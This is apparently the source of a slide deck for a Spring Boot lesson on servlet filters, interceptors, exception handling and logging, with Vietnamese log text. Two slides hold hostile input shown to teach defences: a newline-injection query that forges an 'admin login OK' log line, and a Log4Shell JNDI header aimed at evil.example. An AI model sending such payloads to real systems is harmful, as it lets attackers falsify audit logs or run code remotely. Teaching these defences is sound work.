INFO  [nio-8080-exec-9] [rid=c8baf0d7] LabController: [controller] book()
INFO  [nio-8080-exec-9] [rid=c8baf0d7] ApiAdvice: [advice] lab AI-01 đã kín giờ này ⇒ 409
INFO  [nio-8080-exec-9] [rid=c8baf0d7] TimingInterceptor: [interceptor] afterCompletion ex=-
INFO  [nio-8080-exec-9] [rid=c8baf0d7] RequestIdFilter: [filter] ← 409 2 ms`, { sm: true, hl: [7, 8, 9] })}
${exceptionFlow()}
${box('Always-run rule', `${c('postHandle')} skips on exceptions; ${c('ApiAdvice')} handled it inside DispatcherServlet so ${c('afterCompletion')} sees ${c('ex=-')}. Put timing &amp; cleanup in ${c('afterCompletion')} or filter’s ${c('finally')}.`, 'do2')}`,
  },

  {
    t: 'Request 3: no controller at all (GET /khong-co → 404)',
    body: `
${term(`$ curl localhost:8080/khong-co
{"timestamp":"2026-11-18T17:47:56.223Z","status":404,"error":"Not Found","path":"/khong-co"}
# log:
INFO  [nio-8080-exec-1] [rid=ce3e527d] RequestIdFilter: [filter] → GET /khong-co
INFO  [nio-8080-exec-1] [rid=ce3e527d] TimingInterceptor: [interceptor] preHandle → ResourceHttpRequestHandler
INFO  [nio-8080-exec-1] [rid=ce3e527d] TimingInterceptor: [interceptor] afterCompletion ex=-
INFO  [nio-8080-exec-1] [rid=ce3e527d] RequestIdFilter: [filter] ← 404 1 ms
INFO  [nio-8080-exec-1] [rid=] TimingInterceptor: [interceptor] preHandle → BasicErrorController.error
INFO  [nio-8080-exec-1] [rid=] TimingInterceptor: [interceptor] postHandle
INFO  [nio-8080-exec-1] [rid=] TimingInterceptor: [interceptor] afterCompletion ex=-`, { sm: true, hl: [5, 7, 8] })}
${icards([
  [icoFile, '1. Static lookup', `Handler is ${c('ResourceHttpRequestHandler')} — Spring tried serving a static file named ${c('khong-co')}.`],
  [icoArrow, '2. ERROR dispatch', `Filter ended with 404 and cleared MDC; Tomcat then forwarded to ${c('/error')} (${c('BasicErrorController')}).`],
  [icoFilter, '3. Empty [rid=]', `${c('OncePerRequestFilter')} skips ERROR dispatches by default — override ${c('shouldNotFilterErrorDispatch()')} if needed.`],
], 3, { fs: 18 })}`,
  },

  {
    t: 'Which layer when?',
    body: `
${bang(
  ['Layer', 'Runs where?', 'What it knows', 'Use it for'],
  [
    ['Servlet Filter', 'Before DispatcherServlet', 'Raw HTTP (every request, 404s, static); can wrap or refuse early', 'Request ID + MDC, body limits, CORS, compression, <b>Spring Security</b>'],
    ['HandlerInterceptor', 'Inside DispatcherServlet', `Chosen ${c('HandlerMethod')} and its annotations`, 'Per-endpoint timing, handler audit, annotation-driven checks'],
    ['@ControllerAdvice', 'On controller exceptions', 'Thrown exception type (also body pre-processing)', 'Consistent error format across all controllers (Chapter 5)'],
    ['Aspect (lesson 3.5)', 'Around Spring beans', 'Bean method args &amp; return — <b>not</b> HTTP', 'Logic shared by controllers, scheduled jobs and tests'],
  ],
  { crit: true, co: 19 },
)}
${box('Where is Spring Security?', `A single servlet filter (${c('DelegatingFilterProxy')} ⇒ ${c('FilterChainProxy')}) holding its own chain of security filters, running <b>before</b> ${c('DispatcherServlet')} (Chapter 9).`, 'lam')}`,
  },

  {
    t: 'Common pipeline traps',
    giua: true,
    body: `
${vsd(
  `<ul style="font-size:20px;gap:6px">
    <li>Clean up MDC after ${c('chain.doFilter')} with no ${c('finally')} → exception leaks old ID to the next request</li>
    <li>Put timing or cleanup in ${c('postHandle')} → silently skipped whenever a controller throws</li>
  </ul>`,
  `<ul style="font-size:20px;gap:6px">
    <li>Wrap ${c('chain.doFilter')} in ${c('try { … } finally { MDC.remove("rid"); }')}</li>
    <li>Put always-run interceptor work in ${c('afterCompletion')}, never ${c('postHandle')}</li>
  </ul>`,
  '✗ Trap 1: Leaky cleanup & skipped postHandle',
  '✓ Always-run cleanup',
)}
${vsd(
  `<ul style="font-size:20px;gap:6px">
    <li>Store start time in an interceptor <b>field</b> → race condition! Interceptors are shared singletons (lesson 3.4)</li>
    <li>Add ${c('@Component')} on an interceptor and stop → Spring MVC never runs it</li>
  </ul>`,
  `<ul style="font-size:20px;gap:6px">
    <li>Store per-request state in ${c('req.setAttribute(KEY, val)')} — isolated per request, thread-safe</li>
    <li>Register it in ${c('WebMvcConfigurer.addInterceptors')}</li>
  </ul>`,
  '✗ Trap 2: Shared field & unregistered interceptor',
  '✓ Thread-safe & registered',
)}`,
  },

  {
    t: 'Threads: the same pipeline on virtual threads',
    body: `
${term(`# run again with --spring.threads.virtual.enabled=true
$ curl -i localhost:8080/labs -H 'X-Request-Id: req-an-0001'
INFO  [omcat-handler-0] [rid=req-an-0001] LabController: [controller] labs() trên luồng tomcat-handler-0`, { sm: true, hl: [3] })}
${virtualThreadSvg()}
${box('Lesson 2.5 meets 4.4', `With ${c('spring.threads.virtual.enabled=true')}, each request runs on a virtual thread (${c('tomcat-handler-0')} instead of ${c('http-nio-8080-exec-7')}). The pipeline is identical, and MDC still works because one thread runs the request end to end.`, 'xanh')}`,
  },

  {
    t: 'Compared with Express 5',
    body: `
${two(
  cot(
    js(`import express from 'express';
const app = express();
app.use((req, res, next) => {
  console.log('[mw1] →', req.method, req.url);
  res.on('finish', () => console.log('[mw1] ←', res.statusCode));
  next(); });
app.post('/bookings', (req, res) => {
  console.log('[route] book()');
  throw new Error('lab AI-01 đã kín giờ này'); });
app.use((err, req, res, next) => {
  console.log('[error mw]', err.message, '⇒ 409');
  res.status(409).json({ error: err.message }); });`, { sm: true, hl: [3, 7, 10] }),
    term(`$ curl -X POST localhost:3000/bookings
{"error":"lab AI-01 đã kín giờ này"}
# log:
[mw1] → POST /bookings
[route] book()
[error mw] lab AI-01 đã kín giờ này ⇒ 409
[mw1] ← 409`, { sm: true, title: 'terminal · Node 22 · Express 5.3.0', hl: [6] }),
  ),
  cot(
    bang(
      ['Express 5', 'Spring Boot'],
      [
        [`${c('app.use(mw)')} (global)`, 'Servlet <b>Filter</b>'],
        ['Route middleware', '<b>HandlerInterceptor</b>'],
        ['4-arg error mw', '<b>@ControllerAdvice</b>'],
      ],
      { crit: true, co: 18 },
    ),
    box('One concept vs layers', 'Express has <b>one</b> concept: middleware in order. Spring splits it by what each layer knows (HTTP vs handler vs error).', 'lam'),
    box('🎤 Interview one-liner', '“A Spring <b>filter</b> is Express middleware before the router; an <b>interceptor</b> attaches to the matched route.”', 'xanh'),
  ),
  'r64',
)}`,
  },

  {
    t: '🕵️ Hacker corner: forging log lines (Log Injection)',
    body: `
${java(`@GetMapping("/labs/search")
public List<String> search(@RequestParam String q) {
    log.info("tìm lab q={}", q); // raw user input written straight into a plain-text log
    return List.of(); }`, { sm: true, hl: [3] })}
${term(`$ curl 'localhost:8080/labs/search?q=AI%0AINFO%20%20%5Bnio-8080-exec-9%5D%20%5Brid%3Dreq-admin-01%5D…'
[]
# log:
INFO  [nio-8080-exec-6] [rid=d3310f98] RequestIdFilter: [filter] → GET /labs/search
INFO  [nio-8080-exec-6] [rid=d3310f98] TimingInterceptor: [interceptor] preHandle → LabController.search
INFO  [nio-8080-exec-6] [rid=d3310f98] LabController: tìm lab q=AI
INFO  [nio-8080-exec-9] [rid=req-admin-01] AuthService: admin login OK …
INFO  [nio-8080-exec-6] [rid=d3310f98] RequestIdFilter: [filter] ← 200 3 ms`, { sm: true, hl: [7] })}
${two(
  box('CWE-117 · Log Injection', `The highlighted line was <b>forged by the attacker</b> via ${c('%0A')} (newline) — fooling incident responders and “admin login OK” alert counters.`, 'do2'),
  box('Why Logback wrote it', 'Plain-text loggers write messages verbatim. Anything a user controls — query params, headers, usernames — can break log structure.', ''),
)}`,
  },

  {
    t: 'Log4Shell (CVE-2021-44228) & two defences',
    body: `
${box('🚨 Real incident — Log4Shell · CVE-2021-44228 (10 Dec 2021 · CVSS 10)', `Apache Log4j 2 evaluated ${c('${jndi:ldap://…}')} lookups inside <b>logged messages</b>, turning any logged header or username into remote code execution. Spring Boot defaults to <b>Logback</b> (jar has ${c('log4j-api')}, not ${c('log4j-core')}), so default Boot apps were not directly exploitable.`, 'do2')}
${two(
  cot(
    box('Defence 1: validate headers in Filter', `Our regex ${c('[A-Za-z0-9-]{8,64}')} rejects hostile IDs and generates a safe one.`, 'xanh'),
    term(`$ curl -i localhost:8080/labs \\
  -H 'X-Request-Id: \${jndi:ldap://evil.example/a}'
HTTP/1.1 200
X-Request-Id: 878e142d
# log:
INFO [nio-8080-exec-8] [rid=878e142d]
  RequestIdFilter: [filter] → GET /labs`, { sm: true, hl: [4, 6] }),
  ),
  cot(
    box('Defence 2: ECS structured JSON logging', `One Boot property encodes newlines as literal ${c('\\n')} inside a JSON string.`, 'xanh'),
    term(`# --logging.structured.format.console=ecs
$ curl 'localhost:8080/labs/search?q=AI%0AINFO…'
{"@timestamp":"2026-11-18T17:48:06.826553511Z",
 "log":{"level":"INFO","logger":"…LabController"},
 "process":{"pid":1,"thread":{"name":"http-nio…"}},
 "message":"tìm lab q=AI\\nINFO  [nio-8080-exec-9]
   [rid=req-a…"}`, { sm: true, hl: [6, 7] }),
  ),
)}
<p style="font-size:19px;margin:0;color:#555">Also: keep logging libraries patched, and <b>never log secrets</b> (passwords, tokens, API keys).</p>`,
  },

  {
    t: 'In real life, at work & interviews',
    body: `
${icards([
  [icoSearch, '“Booking failed at 10:42”', `Show ${c('X-Request-Id')} on the error screen so support finds the exact request in seconds. Forward it downstream (Ch 15 tracing).`],
  [icoLayers, '“Where did my body go?”', `A library filter ran first and consumed the stream. Set explicit ${c('@Order')} and print the ${c('/trace')} stack when in doubt.`],
  [icoShield, 'Security review grep', `Search ${c('log.*(request|getParameter|getHeader)')} — every match is user input reaching your logs.`],
], 3, { fs: 18 })}
${box('🎤 Five classic interview questions from this lesson', `<ol style="margin:4px 0 0;font-size:18px;line-height:1.34;gap:3px">
<li><b>Filter vs Interceptor?</b> Servlet layer (every request, raw HTTP) vs inside Spring MVC (knows ${c('HandlerMethod')}).</li>
<li><b>Request path in Spring MVC?</b> Tomcat → Filters → DispatcherServlet → HandlerMapping → preHandle → HandlerAdapter → controller → postHandle/afterCompletion → filters unwind.</li>
<li><b>Why does postHandle sometimes skip?</b> It only runs when the handler succeeds without exception — use ${c('afterCompletion')}.</li>
<li><b>Where does Spring Security sit?</b> A filter (${c('DelegatingFilterProxy')} ⇒ ${c('FilterChainProxy')}) before DispatcherServlet.</li>
<li><b>Log injection &amp; Log4Shell?</b> Attacker input in logs (CWE-117) forges records or (in Log4j 2) ran code. Fix: validate + ECS JSON logs.</li>
</ol>`, 'lam')}`,
  },

  {
    t: 'Practice (20 min): SlowRequestInterceptor',
    body: `
${box('🧪 Task', `Log a <b>WARN</b> when a request exceeds <b>200 ms</b> (method, path, ${c('Controller.method')}, duration, status) — <b>thread-safe</b> under concurrent load.`, 'xanh')}
${java(`@Component
public class SlowRequestInterceptor implements HandlerInterceptor {
    private static final String START = SlowRequestInterceptor.class.getName() + ".start";
    @Override public boolean preHandle(HttpServletRequest req, HttpServletResponse res, Object h) {
        req.setAttribute(START, System.nanoTime()); return true; } // request attr, NOT a field!
    @Override public void afterCompletion(HttpServletRequest req, HttpServletResponse res,
            Object h, Exception ex) {
        long ms = (System.nanoTime() - (long) req.getAttribute(START)) / 1_000_000;
        if (ms > 200 && h instanceof HandlerMethod hm)
            log.warn("SLOW {} {} -> {}.{} took {} ms (status {})", req.getMethod(), req.getRequestURI(),
                hm.getBeanType().getSimpleName(), hm.getMethod().getName(), ms, res.getStatus()); } }`, { sm: true, hl: [5, 6, 9] })}
${term(`$ curl localhost:8080/fast; curl localhost:8080/report
ok
report
WARN … SlowRequestInterceptor: SLOW GET /report -> ReportController.report took 351 ms (status 200)`, { sm: true, hl: [4] })}`,
  },

  {
    t: 'Check yourself',
    to: true,
    giua: true,
    body: `
<ol>
<li>How does a Servlet <b>Filter</b> differ from a <b>HandlerInterceptor</b> — and where does <b>Spring Security</b> sit?</li>
<li>Why did ${c('postHandle')} skip on ${c('POST /bookings')} (409), and why was ${c('[rid=]')} empty on ${c('/error')}?</li>
<li>How can a query parameter forge a log line, and what two defences stop it?</li>
</ol>
${box('Answers', `1) Filter = servlet layer before DispatcherServlet (raw HTTP); Interceptor = inside MVC (knows ${c('HandlerMethod')}); Spring Security = filter (${c('DelegatingFilterProxy')} ⇒ ${c('FilterChainProxy')}). 2) ${c('postHandle')} skips on exceptions; ${c('OncePerRequestFilter')} skips ERROR dispatches by default. 3) ${c('%0A')} injects a newline (CWE-117); stop it by validating headers/IDs and using ECS JSON logging.`, 'xanh')}`,
  },

  {
    t: 'Summary',
    to: true,
    giua: true,
    body: `
<ul>
<li><b>One Tomcat thread</b> runs filters → ${c('DispatcherServlet')} → interceptors → controller</li>
<li><b>Filter</b> = all HTTP · <b>Interceptor</b> = handler-aware · <b>${c('@ControllerAdvice')}</b> = errors</li>
<li>${c('postHandle')} skips on exceptions; ${c('OncePerRequestFilter')} skips ERROR dispatches</li>
<li>Logs are an attack surface (<b>CWE-117</b> / <b>Log4Shell</b>): validate + ECS JSON</li>
<li>Next: <b>Chapter 5 — Validation &amp; consistent errors</b> (${c('ProblemDetail')}, RFC 9457)</li>
</ul>
${box('Go deeper', 'Spring Framework <b>DispatcherServlet</b> docs · Spring Boot <b>Structured logging</b> (ECS, GELF, Logstash) · Verified on Spring Boot 4.1.2 / Tomcat 11.0.27 / Java 21 · Express 5.3.0.', 'lam')}`,
  },
]);
